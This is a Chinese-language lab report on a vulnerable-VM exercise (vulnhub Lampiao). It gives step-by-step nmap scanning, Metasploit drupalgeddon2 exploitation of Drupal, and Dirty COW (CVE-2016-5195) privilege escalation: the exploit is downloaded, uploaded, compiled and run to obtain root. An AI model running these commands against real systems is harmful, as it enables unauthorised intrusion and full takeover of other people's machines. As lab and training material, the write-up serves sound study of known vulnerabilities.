---
title: "Linux 脏牛漏洞提权实验报告"
date: 2026-01-15T09:00:00+08:00
categories: ["网络攻防"]
tags: ["网络攻防", "提权", "Linux提权"]
description: "本次实验使用vulnhub平台的Lampiao靶场复现脏牛漏洞。"
---

本次实验使用vulnhub平台的Lampiao靶场复现脏牛漏洞

## 实验步骤

### 1、配置环境

配置为同一网络环境，攻击机Kali和靶机选择NAT模式

![Linux 脏牛漏洞提权实验报告：1、配置环境 配图 1](/images/security/sec-83fa50bc2fa9.webp)

### 2、IP探测

在Kali上，使用`ifconfig`查看本机IP为192.168.207.129

```
ifconfig
```

![Linux 脏牛漏洞提权实验报告：2、IP探测 配图 2](/images/security/sec-429c5d2deda7.webp)

使用`nmap`工具扫描整个网段，探测靶机的IP地址为192.168.207.130

```
nmap 192.168.207.0/24
```

![Linux 脏牛漏洞提权实验报告：2、IP探测 配图 3](/images/security/sec-76389f229f6e.webp)

继续探测靶机端口开放的服务，发现22、80、1898端口开放服务

```
nmap -p 1-65535 192.168.207.130
```

![Linux 脏牛漏洞提权实验报告：2、IP探测 配图 4](/images/security/sec-c30200f7dd88.webp)

**192.168.207.130:80**

![Linux 脏牛漏洞提权实验报告：2、IP探测 配图 5](/images/security/sec-bf198963fdc7.webp)

**192.168.207.130:1898**

![Linux 脏牛漏洞提权实验报告：2、IP探测 配图 6](/images/security/sec-c290268627fa.webp)

发现1898端口的网页底部存在“Powered by Drupal”字样，得知该网站通过Drupal CMS搭建，可能存在历史漏洞

### 3、漏洞利用

通过`msfconsole`打开msf控制台，搜索Drupal相关模块

```
msfconsole
search Drupal
```

![Linux 脏牛漏洞提权实验报告：3、漏洞利用 配图 7](/images/security/sec-e29b9492d746.webp)

使用`exploit/unix/webapp/drupal_drupalgeddon2`模块，`options`查看具体参数，需要配置靶机IP和PORT，命令如下

```
use exploit/unix/webapp/drupal_drupalgeddon2
options
set RHOSTS 192.168.207.130
set RPORT 1898
```

![Linux 脏牛漏洞提权实验报告：3、漏洞利用 配图 8](/images/security/sec-b6b477024f1e.webp)

![Linux 脏牛漏洞提权实验报告：3、漏洞利用 配图 9](/images/security/sec-d590abbc3302.webp)

使用`exploit`或`run`命令运行，运行成功，使用`getuid`命令查看当前用户权限，当前权限不是root权限，需提权

```
exploit
getuid
```

![Linux 脏牛漏洞提权实验报告：3、漏洞利用 配图 10](/images/security/sec-d10ab53722fb.webp)

![Linux 脏牛漏洞提权实验报告：3、漏洞利用 配图 11](/images/security/sec-82df9e68e8af.webp)

### 4、脏牛提权

上传`linux-exploit-suggester.sh`脚本，下载地址：https://github.com/The-Z-Labs/linux-exploit-suggester

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 12](/images/security/sec-db7410f4802a.webp)

进入shell模式，运行脚本失败，没有权限(Permission denied)，更改文件的执行权限后，可以运行

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 13](/images/security/sec-ee53d70ca24c.webp)

执行成功后，显示相应的提权漏洞，其中就有脏牛漏洞（CVE-2016-5195）

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 14](/images/security/sec-0e1285dbac26.webp)

根据给出的EXP地址，在Kali下载对应EXP，也可以下载官方EXP：https://github.com/gbonacini/CVE-2016-5195

```
wget https://www.exploit-db.com/download/40847  //这里使用这个EXP！！！
```

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 15](/images/security/sec-225ca5d6dc87.webp)

下载成功后，将EXP上传到靶机，命名为yunxuan.cpp

```
upload /root/40847 /tmp/yunxuan.cpp
```

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 16](/images/security/sec-994351206c54.webp)

进入shell模式，对.cpp文件进行编译，编译后得到dcow文件。运行dcow文件，得到root账户密码为dirtyCowFun

```
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow yunxuan.cpp -lutil   //编译exp
python -c 'import pty; pty.spawn("/bin/bash")'   //将简单的shell转换为完全交互式的TTY
./dcow   //执行dcow文件
```

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 17](/images/security/sec-0a5706d4067d.webp)

使用`su root`命令切换为root用户，输入得到的root密码，提权成功

```
su root
whoami
```

![Linux 脏牛漏洞提权实验报告：4、脏牛提权 配图 18](/images/security/sec-a237e34f89c8.webp)
